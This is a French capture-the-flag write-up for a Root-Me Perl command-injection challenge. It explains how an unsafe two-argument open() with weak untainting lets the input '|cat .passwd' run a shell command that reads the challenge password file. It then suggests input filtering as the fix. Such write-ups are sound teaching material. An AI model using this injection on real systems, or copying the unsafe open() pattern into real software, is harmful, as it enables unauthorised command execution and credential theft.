# \[Root-Me\] App \- Script — Perl \- Command Injection

---

## 1\. Analyse du code / comportement

```sh
    #!/usr/bin/perl
     
    delete @ENV{qw(IFS CDPATH ENV BASH_ENV)};
    $ENV{'PATH'}='/bin:/usr/bin';
     
    use strict;
    use warnings;
     
    main();
     
    sub main {
        my ($file, $line) = @_;
     
        menu();
        prompt();
     
        while((my $file = <STDIN>)) {
            chomp $file;
     
            process_file($file);
     
            prompt();
        }
    }
     
    sub prompt {
        local $| = 1;
        print ">>> ";
    }
    sub menu {
        print "*************************\n";
        print "* Stat File Service    *\n";
        print "*************************\n";
    }
     
    sub check_read_access {
        my $f = shift;
     
        if(-f $f) {
            my $filemode = (stat($f))[2];
     
            return ($filemode & 4);
        }
     
        return 0;
    }
     
    sub process_file {
        my $file = shift;
        my $line;
        my ($line_count, $char_count, $word_count) = (0,0,0);
     
        $file =~ /(.+)/;
        $file = $1;
        if(!open(F, $file)) {
            die "[-] Can't open $file: $!\n";
        }
     
     
        while(($line = <F>)) {
            $line_count++;
            $char_count += length $line;
            $word_count += scalar(split/\W+/, $line);
        }
     
        print "~~~ Statistics for \"$file\" ~~~\n";
        print "Lines: $line_count\n";
        print "Words: $word_count\n";
        print "Chars: $char_count\n";
     
        close F;
    }


```

Point clé :

- Le taint /(.+)/ est trop faible, il permet juste de vérifier si l’entrée est vide ou non.  
- **Vulnérabilité identifiée :** open() ouvre le fichier sans filtrer le nom, ça ouvre la porte à une injection de commande.

---

## 2\. Exploitation

```sh
app-script-ch7@challenge02:~$ ./setuid-wrapper ch7.pl 
*************************
* Stat File Service    *
*************************
>>> |cat .passwd
~~~ Statistics for "|cat .passwd" ~~~
Lines: 0
Words: 0
Chars: 0
*********************
```

&nbsp;

Explication :

- En perl, un open à deux arguments peut lire certains caractères spéciaux.  
- Ici, le caractère pipe permet l'exécution d’une commande externe.

---

## 3\. Solution

Filtrer les caractères spéciaux de l’entrée utilisateur.

---

